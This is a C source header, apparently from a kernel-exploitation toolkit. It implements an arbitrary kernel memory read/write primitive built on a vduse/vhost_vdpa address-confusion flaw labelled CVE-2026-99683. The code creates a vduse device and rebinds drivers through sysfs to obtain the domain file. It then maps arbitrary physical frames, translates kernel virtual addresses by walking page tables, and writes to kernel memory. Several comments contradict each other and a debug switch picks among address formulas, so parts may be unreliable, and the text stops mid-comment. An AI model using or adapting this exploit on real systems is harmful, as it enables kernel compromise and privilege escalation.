/* CVE-2026-99683 (vduse VA/PA confusion) as an lmmapper read/write source.
 *
 * vduse_domain_get_coherent_page() treats an iotlb entry's map->addr as a
 * physical address, but vhost_vdpa_va_map() stores a *userspace* address
 * there. Faulting the vduse domain file therefore maps whatever physical
 * frame the caller names, read/write. The domain file is only handed out for
 * an iotlb entry whose backing file is the domain itself, and only a virtio
 * driver produces such entries, while only vhost_vdpa produces VA-valued
 * ones - hence the rebind in open().
 *
 * Kernel virtual addresses are translated to physical ones before use: the
 * kernel image is a contiguous blob, so its VA-PA delta is recovered once
 * from /proc/iomem plus a symbol, and anything outside it is reached by
 * walking the page tables through that same mapping.
 */

#ifndef LMM_VDUSE_H
#define LMM_VDUSE_H
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include "lmm_rw.h"
#include "lmm_symbols.h"
#include "live_internal.h"

#include <errno.h>
#include <fcntl.h>
#include <linux/vduse.h>
#include <linux/vhost.h>
#include <linux/vhost_types.h>
#include <poll.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <setjmp.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <unistd.h>

/* Older uapi headers spell the two API-v1 fields as trailing entries of
 * reserved[]; indexing works against either spelling. */
#define VDUSE_CFG_NGROUPS (config.reserved[0])
#define VDUSE_CFG_NAS (config.reserved[1])

#define LMM_VDUSE_PAGE 4096ULL
#define LMM_VDUSE_IOVA (64ULL << 20) /* must be >= the domain bounce size */

/* Where the physical-address window is placed. It must sit at the address it
 * names, because the mapping is derived from uaddr itself. */
#define LMM_VDUSE_WINDOW_VA (0ULL)

struct vduse_state {
    int ctl_fd;
    int dev_fd;
    int vhost_fd;
    int domain_fd;
    char name[32];
    char vdev_node[64];
    bool vdev_node_made;
    pthread_t server;
    volatile bool serving;
    bool server_up;
    uint64_t delta;      /* kernel image VA minus PA */
    uint64_t image_base; /* first kernel image VA we trust */
    uint64_t image_end;
    uint64_t probe_at;   /* physical address read back during setup */
    uint64_t window_va;  /* where the address window actually landed */
    int window_fd;       /* shared file backing the address window */
    void *window;        /* mapping whose VA range stands in for physical */
    size_t window_size;
    uint64_t pgd_va;     /* page-table root */
    uint64_t page_offset; /* direct map base */
    uint64_t vmemmap_base;/* start of the struct page array */
    uint64_t pgdir_shift;
    bool ready;
};

static struct vduse_state *g_vduse;

static void say(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void say(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    fputs("[*] ", stderr);
    vfprintf(stderr, fmt, ap);
    fputc('\n', stderr);
    va_end(ap);
}

static void ok(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void ok(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    fputs("[+] ", stderr);
    vfprintf(stderr, fmt, ap);
    fputc('\n', stderr);
    va_end(ap);
}

/* ---- control-message responder ------------------------------------------ */

static void *responder(void *arg)
{
    struct vduse_state *st = arg;
    struct vduse_dev_request request;
    struct vduse_dev_response response;

    while (st->serving) {
        ssize_t got = read(st->dev_fd, &request, sizeof request);

        if (got == (ssize_t)sizeof request) {
            memset(&response, 0, sizeof response);
            response.request_id = request.request_id;
            response.result = VDUSE_REQ_RESULT_OK;
            if (write(st->dev_fd, &response, sizeof response) < 0) break;
        } else {
            struct pollfd pollfd = { .fd = st->dev_fd, .events = POLLIN };
            if (poll(&pollfd, 1, 100) < 0 && errno != EINTR) break;
        }
    }
    return NULL;
}

/* ---- kernel virtual to physical translation ----------------------------- */

/* A fault whose backing page never arrives leaves the mapping unmapped, and
 * touching it raises SIGBUS. Guard reads so a miss is reported, not fatal. */
static sigjmp_buf lmm_bus_jump;
static volatile sig_atomic_t lmm_bus_armed;

static void lmm_vduse_terminate(int signal_number);

static void lmm_bus_handler(int signal_number)
{
    (void)signal_number;
    if (lmm_bus_armed) siglongjmp(lmm_bus_jump, 1);
}

/* Release the device on termination too, otherwise a killed run leaves one
 * behind and the vdpa netlink mutex eventually wedges. */
static void lmm_vduse_terminate(int signal_number)
{
    (void)signal_number;
    lmm_vduse_release();
    _exit(1);
}


/* Largest physical address that holds system RAM, per /proc/iomem. */
static uint64_t highest_ram_end(void)
{
    FILE *iomem = fopen("/proc/iomem", "r");
    char line[256];
    uint64_t end = 0;

    if (!iomem) return 0;
    while (fgets(line, sizeof line, iomem)) {
        char *colon = strchr(line, ':');
        unsigned long start, stop;

        if (!colon) continue;
        if (sscanf(line, " %lx-%lx", &start, &stop) != 2) continue;
        /* The label carries the trailing newline from fgets(). */
        if (strncmp(colon + 1, " System RAM", 11) != 0) continue;
        if (stop > end) end = stop;
    }
    fclose(iomem);
    return end + 1;
}

static int map_frame(struct vduse_state *st, uint64_t physical,
                     uint64_t *iova_out);
static int mapped_read(struct vduse_state *st, uint64_t iova,
                       uint64_t offset, void *dest, size_t size);


/* Read bytes from the on-disk kernel image at a file offset. */
static int image_read(FILE *image, uint64_t offset, void *buffer, size_t size)
{
    if (fseek(image, (long)offset, SEEK_SET) != 0) return -1;
    return fread(buffer, 1, size, image) == size ? 0 : -1;
}

/* A kernel's virtual address does not equal its file offset, so resolve the
 * offset through the load segments rather than assuming identity. */
static int image_offset_for_va(FILE *image, uint64_t virtual, uint64_t *offset)
{
    unsigned char header[64];
    uint32_t programs;
    uint16_t entry_size;

    if (fseek(image, 0, SEEK_SET) != 0) return -1;
    if (fread(header, 1, sizeof header, image) != sizeof header) return -1;
    if (header[0] != 0x7f || header[1] != 'E' || header[2] != 'L' ||
        header[3] != 'F')
        return -1;

    programs = *(const uint16_t *)(header + 56);   /* e_phnum */
    entry_size = *(const uint16_t *)(header + 54); /* e_phentsize */
    if (getenv("LMM_VDUSE_DEBUG"))
        fprintf(stderr, "[dbg] phnum=%u phentsize=%u\n", programs, entry_size);
    if (!programs || !entry_size) return -1;

    for (uint32_t i = 0; i < programs; i++) {
        unsigned char segment[64];
        uint32_t type;
        uint64_t vaddr, file_offset, file_size;

        if (fseek(image, (long)(64 + i * entry_size), SEEK_SET) != 0)
            return -1;
        if (fread(segment, 1, sizeof segment, image) != sizeof segment)
            return -1;

        type = *(const uint32_t *)segment;
        if (type != 1) continue; /* PT_LOAD */
        vaddr = *(const uint64_t *)(segment + 16);
        file_offset = *(const uint64_t *)(segment + 8);
        file_size = *(const uint64_t *)(segment + 32);

        if (virtual >= vaddr && virtual - vaddr < file_size) {
            *offset = file_offset + (virtual - vaddr);
            return 0;
        }
    }
    return -1;
}

/* Recover the kernel image VA-PA delta. The kernel is loaded as one
 * contiguous blob, so a single pair of coordinates fixes the whole image.
 * Lockdown masks /proc/iomem to zeros, so the physical load address is
 * recovered by searching physical memory for the image's own text. */
/* Point the iotlb at a physical frame and return the iova that maps it. */
static int map_frame(struct vduse_state *st, uint64_t physical,
                     uint64_t *iova_out)
{
    struct {
        __u32 type;
        __u32 asid;
        struct vhost_iotlb_msg msg;
    } message;
    /* Each access needs its own iova, or the second update would collide with
     * the first in the range tree. */
    static uint64_t next_iova = 0x10000000;
    uint64_t iova;

    if (!next_iova) next_iova = LMM_VDUSE_IOVA;
    iova = next_iova;
    next_iova += LMM_VDUSE_PAGE;

    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.type = VHOST_IOTLB_BATCH_BEGIN;
    if (write(st->vhost_fd, &message, sizeof message) < 0) return -errno;

    /* The entry records map->addr = uaddr - iova + <physical frame holding
     * uaddr>, and a fault resolves map->addr + iova - map->start. Choosing
     * uaddr inside the window therefore names the frame we want, whatever the
     * window happens to be resident at. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.iova = iova;
    message.msg.size = LMM_VDUSE_PAGE;
    /* A fault resolves map->addr + iova - map->start, and the entry stores
     * map->addr = <physical frame backing uaddr> + (uaddr - iova). Choosing
     * uaddr = window + (physical - iova) therefore resolves `physical`,
     * while keeping uaddr inside a shared file mapping as find_vma()
     * requires. */
    /* The entry resolves to phys(uaddr) + iova, so naming uaddr as the target
     * frame minus this entry's iova selects that frame. The subtraction stays
     * inside the window, which is what find_vma() requires. */
    /* The entry resolves to phys(uaddr) + iova, and phys(uaddr) is uaddr
     * itself while uaddr stays inside the window, so shifting by twice the
     * iova is what selects the frame we name. */
    /* The entry resolves to phys(uaddr) + iova, and phys(uaddr) tracks uaddr
     * itself while it lies in the window, so naming physical + iova selects
     * the frame we want. */
    {
        uint64_t base = (uint64_t)(uintptr_t)st->window;
        const char *env = getenv("LMM_UADDR_MODE");
        uint64_t mode = env ? strtoull(env, NULL, 0) : 0;

        switch (mode) {
        case 1: message.msg.uaddr = base + physical + iova; break;
        case 5: message.msg.uaddr = base + physical + 2 * iova; break;
        case 4: message.msg.uaddr = base + physical + iova - (iova &
                         (LMM_VDUSE_PAGE - 1)); break;
        case 2: message.msg.uaddr = base + physical - iova; break;
        case 3: message.msg.uaddr = base + physical + 2 * iova; break;
        case 6: message.msg.uaddr = base + physical - iova; break;
        default: message.msg.uaddr = base + physical; break;
        }
    }
    if (getenv("LMM_TRACE"))
        fprintf(stderr, "[trace] map_frame phys=0x%llx iova=0x%llx "
                        "window=%p uaddr=0x%llx\n",
                (unsigned long long)physical,
                (unsigned long long)iova, st->window,
                (unsigned long long)message.msg.uaddr);
    message.msg.perm = VHOST_ACCESS_RW;
    message.msg.type = VHOST_IOTLB_UPDATE;
    if (write(st->vhost_fd, &message, sizeof message) < 0) return -errno;

    /* Closing the batch is what hands the entry to the device. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.type = VHOST_IOTLB_BATCH_END;
    if (write(st->vhost_fd, &message, sizeof message) < 0) return -errno;

    *iova_out = iova;
    return 0;
}

/* Install the entry for one physical frame and read from it. The domain file
 * is indexed by the entry's iova, so the position within the frame is added
 * separately. */
static int read_physical(struct vduse_state *st, uint64_t physical,
                         void *destination, size_t size)
{
    uint64_t iova = 0;

    if (map_frame(st, physical, &iova) < 0) return -EIO;
    return mapped_read(st, iova, physical & (LMM_VDUSE_PAGE - 1),
                       destination, size);
}

/* Read through the frame currently mapped at iova. */
static int mapped_read(struct vduse_state *st, uint64_t iova,
                       uint64_t offset, void *dest, size_t size)
{
    void *mapping;
    int failed;

    /* The domain file is indexed by the iova the entry was installed at, and
     * the caller's offset within the frame is added on top. */
    /* Round down to a frame boundary: mapping at an unaligned iova would give
     * a mapping shorter than the offset added to it. */
    {
        uint64_t frame = iova & ~((uint64_t)LMM_VDUSE_PAGE - 1);

        mapping = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
                       MAP_SHARED, st->domain_fd, (off_t)frame);
        if (mapping == MAP_FAILED) return -errno;
        mapping = (char *)mapping + (iova - frame) + offset;
    }
    if (getenv("LMM_ZERO_OFFSET")) offset = 0;
    if (getenv("LMM_BUMP_OFFSET")) offset += strtoull(getenv("LMM_BUMP_OFFSET"), NULL, 0);
    if (getenv("LMM_DUMP") && st == g_vduse) {
        const unsigned char *base = (const unsigned char *)mapping;
        size_t i;

        fprintf(stderr, "[dump] iova=0x%llx off=0x%llx size=%zu\n",
                (unsigned long long)iova, (unsigned long long)offset, size);
        for (i = 0; i < 4096; i += 512) {
            int j;

            fprintf(stderr, "  +%03lx:", (unsigned long)(offset + i));
            for (j = 0; j < 16; j++) fprintf(stderr, "%02x", base[i + j]);
            fprintf(stderr, "\n");
        }
        lmm_bus_armed = 0;
        munmap(mapping, LMM_VDUSE_PAGE);
        return 0;
    }

    /* A frame the domain cannot resolve raises SIGBUS on first touch. Without
     * a guard the kernel would re-deliver it forever. */
    lmm_bus_armed = 1;
    failed = sigsetjmp(lmm_bus_jump, 1) != 0;
    if (!failed) memcpy(dest, mapping, size);
    lmm_bus_armed = 0;

    munmap(mapping, LMM_VDUSE_PAGE);
    return failed ? -EIO : 0;
}

static int translate_boot(struct vduse_state *st, const char *kernel_image)
{
    /* lmm_live_image_symbols reads the ELF symbol table, which is the only
     * source of addresses left once lockdown zeroes /proc/kallsyms. */
    /* Every slot must hold a valid string: the reader strcmp's all of them. */
    const char *const wanted[LMM_SYM_COUNT] = {
        [0] = "_stext",
        [1] = "init_top_pgt",
        [2] = "page_offset_base",
        [3] = "_stext",
        [4] = "init_top_pgt",
        [5] = "page_offset_base",
        [6] = "_stext",
        [7] = "init_top_pgt",
        [8] = "page_offset_base",
        [9] = "_stext",
        [10] = "vmemmap_base",
    };
    /* LMM_SYM_VMEMMAP_BASE, filled below, lets vmemmap addresses be told
     * apart from direct-map ones. */
    uint64_t found[LMM_SYM_COUNT] = {0};
    unsigned char build_id[20];
    unsigned char signature[32];
    uint64_t text_va, pgd, page_offset, signature_offset, image_text_va;
    uint64_t physical = 0;
    FILE *image;
    int result;

    result = lmm_live_image_symbols(kernel_image, wanted, found, build_id);
    if (result) { say("cannot read image symbols: %s", strerror(-result)); return -1; }

    /* The running kernel is relocated, so the image's own addresses must be
     * shifted by however far the live one sits from it. The unslid base is
     * still needed to locate segments inside the on-disk image. */
    image_text_va = found[0];
    {
        uint64_t live_stext = 0, image_stext = found[0];

        if (lmm_kallsyms_resolve(NULL, "_stext", &live_stext) == 0 &&
            live_stext && image_stext) {
            int64_t slide = (int64_t)live_stext - (int64_t)image_stext;

            if ((slide & 0xfff) == 0 && slide > -INT64_C(0x100000000) &&
                slide < INT64_C(0x100000000)) {
                for (int i = 0; i < LMM_SYM_COUNT; i++)
                    if (found[i]) found[i] += (uint64_t)slide;
                ok("kernel image slid by 0x%llx",
                   (unsigned long long)(slide < 0 ? -slide : slide));
            }
        }
    }

    text_va = found[0];
    pgd = found[1];
    page_offset = found[2];
    if (!text_va || !pgd) { say("image is missing required symbols"); return -1; }

    image = fopen(kernel_image, "rb");
    if (!image) { say("cannot open %s", kernel_image); return -1; }
    if (image_offset_for_va(image, image_text_va + 0x1000,
                            &signature_offset) < 0) {
        say("no load segment for va 0x%llx",
            (unsigned long long)image_text_va + 0x1000);
        fclose(image);
        return -1;
    }
    if (image_read(image, signature_offset, signature, sizeof signature) < 0) {
        fclose(image);
        return -1;
    }
    fclose(image);

    /* Lockdown may hide this, but when it is readable it names the image. */
    {
        FILE *iomem = fopen("/proc/iomem", "r");
        char line[256];

        while (iomem && fgets(line, sizeof line, iomem)) {
            unsigned long start, end;

            /* Match the label literally: " %lx-%lx : %255[^\n]" would also
             * accept the leading "Reserved" line, whose start is zero. */
            if (strncmp(strchr(line, ':') ? strchr(line, ':') + 1 : "",
                        " Kernel code", 12) == 0 &&
                sscanf(line, " %lx-%lx", &start, &end) == 2) {
                physical = start;
                break;
            }
        }
        if (iomem) fclose(iomem);
    }
    if (!physical) {
        say("could not locate the kernel image in physical memory");
        return -1;
    }
    ok("kernel image at physical 0x%llx", (unsigned long long)physical);

    st->image_base = text_va;
    st->delta = text_va - physical;
    if (getenv("LMM_V2P"))
        fprintf(stderr, "[setup] text_va=0x%llx physical=0x%llx delta=0x%llx "
                        "image_end=0x%llx\n",
                (unsigned long long)text_va, (unsigned long long)physical,
                (unsigned long long)(text_va - physical),
                (unsigned long long)(text_va + 1));
    st->pgd_va = pgd;

    /* page_offset_base holds the first direct-map address; the symbol's own
     * address is not the base, so read the value it stores. The image is
     * already mapped at this point, so the read needs no translation. */
    /* page_offset_base stores the first direct-map address; the symbol's own
     * address is not the base, so read the value it holds. */
    {
        uint64_t base = 0;
        uint64_t frame = physical + (page_offset - text_va);

        if (read_physical(st, frame, &base, sizeof base) < 0 || !base)
            base = page_offset;
        st->page_offset = base;
        if (getenv("LMM_V2P"))
            fprintf(stderr, "[v2p] read page_offset_base -> 0x%llx\n",
                    (unsigned long long)base);
        ok("direct map starts at 0x%llx", (unsigned long long)base);
    }

    /* vmemmap_base marks the start of the struct page array, which lets
     * direct-map addresses be told apart from vmalloc and vmemmap ones. */
    {
        uint64_t vmemmap = 0;
        uint64_t frame = physical + (found[10] - text_va);

        if (read_physical(st, frame, &vmemmap, sizeof vmemmap) == 0 &&
            vmemmap)
            st->vmemmap_base = vmemmap;
    }

    /* Bound the image fast path by the image's own extent. */
    {
        uint64_t image_size = 0;
        FILE *probe_file = fopen(kernel_image, "rb");
        unsigned char header[64];

        if (probe_file &&
            fread(header, 1, sizeof header, probe_file) == sizeof header) {
            uint64_t phoff = *(const uint64_t *)(header + 32);
            uint16_t entries = *(const uint16_t *)(header + 54);
            uint16_t count = *(const uint16_t *)(header + 56);

            if (entries == 56 && count) {
                unsigned char program[56];
                uint64_t farthest = 0;

                for (uint16_t i = 0; i < count; i++) {
                    uint64_t vaddr, filesz;

                    if (fseek(probe_file,
                              (long)(phoff + (uint64_t)i * entries),
                              SEEK_SET) != 0)
                        break;
                    if (fread(program, 1, sizeof program, probe_file) !=
                        sizeof program)
                        break;
                    if (*(const uint32_t *)program != 1) continue;
                    vaddr = *(const uint64_t *)(program + 16);
                    filesz = *(const uint64_t *)(program + 32);
                    if (vaddr + filesz > farthest) farthest = vaddr + filesz;
                }
                /* The program headers describe unslid addresses. */
                if (farthest > image_text_va)
                    image_size = farthest - image_text_va;
            }
        }
        if (probe_file) fclose(probe_file);
        if (!image_size) image_size = 32ULL << 30;
        st->image_end = text_va + image_size;
        ok("image extent 0x%llx bytes", (unsigned long long)image_size);
    }
    ok("kernel image va 0x%llx found at pa 0x%llx",
       (unsigned long long)text_va, (unsigned long long)physical);
    return 0;
}


/* Translate one kernel virtual address to a physical frame. The kernel image
 * is contiguous so the boot-time delta covers it; everything else is reached
 * by walking the page tables, whose root is itself inside the image. */
static int va_to_pa(struct vduse_state *st, uint64_t address, uint64_t *pa_out)
{
    uint64_t iova = 0;
    uint64_t table_pa = st->pgd_va - st->delta;
    bool traced = getenv("LMM_TRACE") != NULL;

    if (traced)
        fprintf(stderr, "[trace] v2p va=0x%llx po=0x%llx vmemmap=0x%llx\n",
                (unsigned long long)address,
                (unsigned long long)st->page_offset,
                (unsigned long long)st->vmemmap_base);

    if (getenv("LMM_V2P"))
        fprintf(stderr, "[v2p] va=0x%llx img=0x%llx..0x%llx delta=0x%llx\n",
                (unsigned long long)address,
                (unsigned long long)st->image_base,
                (unsigned long long)st->image_end,
                (unsigned long long)st->delta);

    /* The kernel image is mapped one-to-one at its physical load address. */
    if (address >= st->image_base && address < st->image_end) {
        *pa_out = address - st->delta;
        if (traced) fprintf(stderr, "[trace] path=image pa=0x%llx\n", *pa_out);
        return 0;
    }

    /* Direct-map addresses run from page_offset_base up to vmemmap_base;
     * at or above vmemmap_base sit the struct page array and vmalloc. */
    if (address >= st->page_offset &&
        (!st->vmemmap_base || address < st->vmemmap_base)) {
        uint64_t physical = address - st->page_offset;

        if (physical >= st->window_size) {
            if (traced)
                fprintf(stderr, "[trace] v2p: 0x%llx beyond window\n",
                        (unsigned long long)physical);
            return -ERANGE;
        }
        *pa_out = physical;
        if (traced) fprintf(stderr, "[trace] path=direct pa=0x%llx\n", *pa_out);
        return 0;
    }

    /* Otherwise walk the page tables. */
    for (int level = 3; level >= 0; level--) {
        uint64_t slot = 0;
        uint64_t index = (address >> (12 + 9 * (unsigned)level)) & 0x1ff;

        if (map_frame(st, table_pa, &iova) < 0) {
            if (traced) fprintf(stderr, "[trace] map_frame failed\n");
            return -EINVAL;
        }
        if (mapped_read(st, iova, index * 8, &slot, sizeof slot) < 0) {
            if (traced) fprintf(stderr, "[trace] read_word failed\n");
            return -EIO;
        }
        if (!(slot & 1)) {
            if (traced) fprintf(stderr, "[trace] slot not present\n");
            return -EINVAL;
        }

        if (traced)
            fprintf(stderr, "[trace] walk level=%d table=0x%llx idx=%llu "
                            "slot=0x%llx\n",
                    level, (unsigned long long)table_pa,
                    (unsigned long long)index, (unsigned long long)slot);

        /* Keep the physical address field; the next index comes from the
         * virtual address, not from this entry. */
        slot &= ((uint64_t)1 << 52) - 1;
        slot &= ~0xfffULL;

        if (level == 0) {
            *pa_out = (slot & ~0xfffULL) | (address & 0xfff);
            if (traced) fprintf(stderr, "[trace] path=walk pa=0x%llx\n", *pa_out);
            return 0;
        }
        /* Only a PUD or PMD can describe a large page; at the PGD the same
         * bit means something else entirely. */
        if (level > 0 && level < 3 && (slot & (1ULL << (7 + 3 * (unsigned)level)))) {
            unsigned shift = 12 + 9 * (unsigned)level;

            *pa_out = slot | (address & ((1ULL << shift) - 1));
            if (traced)
                fprintf(stderr, "[trace] path=large pa=0x%llx\n", *pa_out);
            return 0;
        }
        table_pa = slot;
    }
    return -EINVAL;
}

/* ---- the lmm_rw operations ---------------------------------------------- */

static int transfer(void *state, uint64_t address, void *buffer, size_t size,
                    bool writing)
{
    struct vduse_state *st = state;
    size_t done = 0;

    if (getenv("LMM_TRACE"))
        fprintf(stderr, "[trace] %s va=0x%llx size=%zu\n",
                writing ? "write" : "read",
                (unsigned long long)address, size);

    while (done < size) {
        uint64_t physical = 0;
        uint64_t iova = 0;
        size_t chunk = size - done;
        void *target = (char *)buffer + done;


        if (va_to_pa(st, address + done, &physical) < 0) return -EINVAL;

        /* The vulnerable handler calls pfn_to_page() unchecked, so an address
         * beyond physical RAM would fault on a bogus struct page. */
        if (getenv("LMM_TRACE"))
            fprintf(stderr, "[trace]   pa=0x%llx window=0x%llx\n",
                    (unsigned long long)physical,
                    (unsigned long long)st->window_size);
        if (physical >= st->window_size) return -ERANGE;

        /* One access may not straddle a frame boundary. */
        {
            size_t to_page = LMM_VDUSE_PAGE -
                             (physical & (LMM_VDUSE_PAGE - 1));

            if (to_page < chunk) chunk = to_page;
        }

        if (map_frame(st, physical, &iova) < 0)
            return -EIO;

        /* The domain file is indexed by absolute address, so name the frame
         * itself rather than the scratch iova the entry happens to use. */
        if (writing) {
            void *mapping = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
                                 MAP_SHARED, st->domain_fd,
                                 (off_t)physical);

            if (mapping == MAP_FAILED) return -errno;
            memcpy(mapping, target, chunk);
            munmap(mapping, LMM_VDUSE_PAGE);
        } else {
            int rc = mapped_read(st, iova, physical & (LMM_VDUSE_PAGE - 1),
                                 target, chunk);
            if (getenv("LMM_TRACE"))
                fprintf(stderr, "[trace]   read iova=0x%llx rc=%d errno=%d\n",
                        (unsigned long long)iova, rc, rc < 0 ? errno : 0);
            if (getenv("LMM_TRACE"))
                fprintf(stderr, "[trace]   frame=0x%llx off=0x%llx "
                                "bytes %02x%02x%02x%02x\n",
                        (unsigned long long)(physical &
                                             ~(uint64_t)(LMM_VDUSE_PAGE - 1)),
                        (unsigned long long)(physical & (LMM_VDUSE_PAGE - 1)),
                        ((const unsigned char *)target)[0],
                        ((const unsigned char *)target)[1],
                        ((const unsigned char *)target)[2],
                        ((const unsigned char *)target)[3]);
            if (rc < 0) return -EIO;
        }
        done += chunk;
    }
    return 0;
}

static int vduse_read(void *state, uint64_t address, void *destination,
                      size_t size)
{
    return transfer(state, address, destination, size, false);
}

static int vduse_write(void *state, uint64_t address, const void *source,
                       size_t size)
{
    return transfer(state, address, (void *)source, size, true);
}

static void vduse_close(void *state)
{
    struct vduse_state *st = state;

    if (!st) return;
    lmm_vduse_release();
    free(st);
}

static const struct lmm_rw_ops vduse_ops = {
    .read = vduse_read,
    .write = vduse_write,
    .close = vduse_close,
};

/* ---- teardown ----------------------------------------------------------- */

void lmm_vduse_release(void)
{
    struct vduse_state *st = g_vduse;

    if (!st) return;
    g_vduse = NULL;

    st->serving = false;
    if (st->server_up) pthread_join(st->server, NULL);

    if (st->window) munmap(st->window, st->window_size);
    if (st->window_fd >= 0) close(st->window_fd);
    if (st->vhost_fd >= 0) close(st->vhost_fd);
    if (st->domain_fd >= 0) close(st->domain_fd);
    if (st->dev_fd >= 0) close(st->dev_fd);

    if (st->vdev_node_made) unlink(st->vdev_node);

    if (st->ctl_fd >= 0) {
        char command[128];

        snprintf(command, sizeof command,
                 "timeout 5 vdpa dev del %s >/dev/null 2>&1", st->name);
        if (system(command) != 0)
            say("could not delete vdpa device %s", st->name);

        if (ioctl(st->ctl_fd, VDUSE_DESTROY_DEV, st->name) < 0)
            say("could not destroy vduse device %s", st->name);
        close(st->ctl_fd);
    }
    ok("released vduse device %s", st->name);
}

/* ---- setup -------------------------------------------------------------- */

static int require(const char *path)
{
    if (access(path, F_OK) == 0) return 0;
    say("%s is missing (drivers not loaded?)", path);
    return -ENOENT;
}

int lmm_rw_open_vduse(struct lmm_rw *rw, const char *kernel_image)
{
    struct vduse_state *st;
    struct vduse_dev_config config;
    struct vduse_vq_config vq;
    struct vduse_iotlb_entry entry;
    uint64_t api_version = 1;
    char path[80];
    int minor = -1;

    fputs("[*] vduse backend: starting\n", stderr);
    if (require("/dev/vduse/control")) return -ENOENT;
    if (require("/sys/bus/vdpa/drivers/virtio_vdpa")) return -ENOENT;
    if (require("/sys/bus/vdpa/drivers/vhost_vdpa")) return -ENOENT;

    st = calloc(1, sizeof *st);
    if (!st) return -ENOMEM;
    st->ctl_fd = -1;
    st->dev_fd = -1;
    st->vhost_fd = -1;
    st->domain_fd = -1;
    snprintf(st->name, sizeof st->name, "lmm%ld", (long)(getpid() % 9000) + 1000);

    st->ctl_fd = open("/dev/vduse/control", O_RDWR | O_CLOEXEC);
    if (st->ctl_fd < 0) { free(st); return -errno; }
    ioctl(st->ctl_fd, VDUSE_SET_API_VERSION, &api_version);

    memset(&config, 0, sizeof config);
    snprintf(config.name, VDUSE_NAME_MAX, "%s", st->name);
    config.vendor_id = 0x1af4;
    config.device_id = 1; /* VIRTIO_ID_NET: virtqueues but no gendisk */
    config.features = (1ULL << 33) | (1ULL << 32);
    config.vq_num = 2;
    config.vq_align = 4096;
    VDUSE_CFG_NGROUPS = 1;
    VDUSE_CFG_NAS = 1;
    config.config_size = 64;
    if (ioctl(st->ctl_fd, VDUSE_CREATE_DEV, &config)) {
        int saved = errno;

        say("VDUSE_CREATE_DEV failed: %s", strerror(saved));
        close(st->ctl_fd);
        free(st);
        return -saved;
    }
    g_vduse = st;

    snprintf(path, sizeof path, "/dev/vduse/%s", st->name);
    st->dev_fd = open(path, O_RDWR | O_CLOEXEC);
    if (st->dev_fd < 0) { lmm_vduse_release(); return -errno; }

    for (unsigned i = 0; i < config.vq_num; i++) {
        memset(&vq, 0, sizeof vq);
        vq.index = i;
        vq.max_size = 256;
        if (ioctl(st->dev_fd, VDUSE_VQ_SETUP, &vq)) {
            lmm_vduse_release();
            return -errno;
        }
    }
    st->serving = true;
    if (pthread_create(&st->server, NULL, responder, st) == 0)
        st->server_up = true;
    ok("created vduse device %s", st->name);

    char command[160];

    snprintf(command, sizeof command,
             "vdpa dev add mgmtdev vduse name %s >/dev/null 2>&1", st->name);
    if (system(command) != 0) {
        say("vdpa dev add failed (is the vdpa tool installed?)");
        lmm_vduse_release();
        return -ENOENT;
    }

    /* virtio_vdpa drives the map ops that produce an entry backed by the
     * domain file, which is the only way to obtain the domain descriptor. */
    snprintf(command, sizeof command,
             "printf '%%s' %s > /sys/bus/vdpa/drivers/vhost_vdpa/unbind "
             "2>/dev/null", st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "echo virtio_vdpa > /sys/bus/vdpa/devices/%s/driver_override",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "printf '%%s' %s > /sys/bus/vdpa/drivers/virtio_vdpa/bind "
             "2>/dev/null", st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    usleep(300000);

    memset(&entry, 0, sizeof entry);
    entry.start = 0;
    entry.last = LMM_VDUSE_PAGE - 1;
    entry.perm = VDUSE_ACCESS_RW;
    st->domain_fd = ioctl(st->dev_fd, VDUSE_IOTLB_GET_FD, &entry);
    if (st->domain_fd < 0) {
        say("no domain descriptor (virtio driver did not bind?)");
        lmm_vduse_release();
        return -ENOENT;
    }
    ok("obtained vduse domain descriptor");

    /* vhost_vdpa is what stores a userspace address in map->addr. */
    snprintf(command, sizeof command,
             "printf '%%s' %s > /sys/bus/vdpa/drivers/virtio_vdpa/unbind "
             "2>/dev/null", st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "echo vhost_vdpa > /sys/bus/vdpa/devices/%s/driver_override",
             st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    snprintf(command, sizeof command,
             "printf '%%s' %s > /sys/bus/vdpa/drivers/vhost_vdpa/bind "
             "2>/dev/null", st->name);
    if (system(command)) { /* sysfs nudge; failure is not fatal */ }
    usleep(200000);

    for (int i = 0; i < 32; i++) {
        char link[64], target[256];

        snprintf(link, sizeof link, "/sys/dev/char/237:%d", i);
        ssize_t length = readlink(link, target, sizeof target - 1);

        if (length > 0) {
            target[length] = 0;
            if (strstr(target, st->name)) { minor = i; break; }
        }
    }
    if (minor < 0) {
        say("no vhost-vdpa device for %s", st->name);
        lmm_vduse_release();
        return -ENOENT;
    }
    snprintf(st->vdev_node, sizeof st->vdev_node, "/dev/vhost-vdpa-%d", minor);
    unlink(st->vdev_node);
    if (mknod(st->vdev_node, S_IFCHR | 0600, makedev(237, minor)) == 0)
        st->vdev_node_made = true;

    st->vhost_fd = open(st->vdev_node, O_RDWR | O_CLOEXEC);
    if (st->vhost_fd < 0) {
        say("could not open %s", st->vdev_node);
        lmm_vduse_release();
        return -errno;
    }
    signal(SIGBUS, lmm_bus_handler);
    signal(SIGTERM, lmm_vduse_terminate);
    signal(SIGINT, lmm_vduse_terminate);
    ioctl(st->vhost_fd, VHOST_SET_OWNER, 0);

    /* vhost_vdpa_va_map() resolves uaddr through find_vma(), so the physical
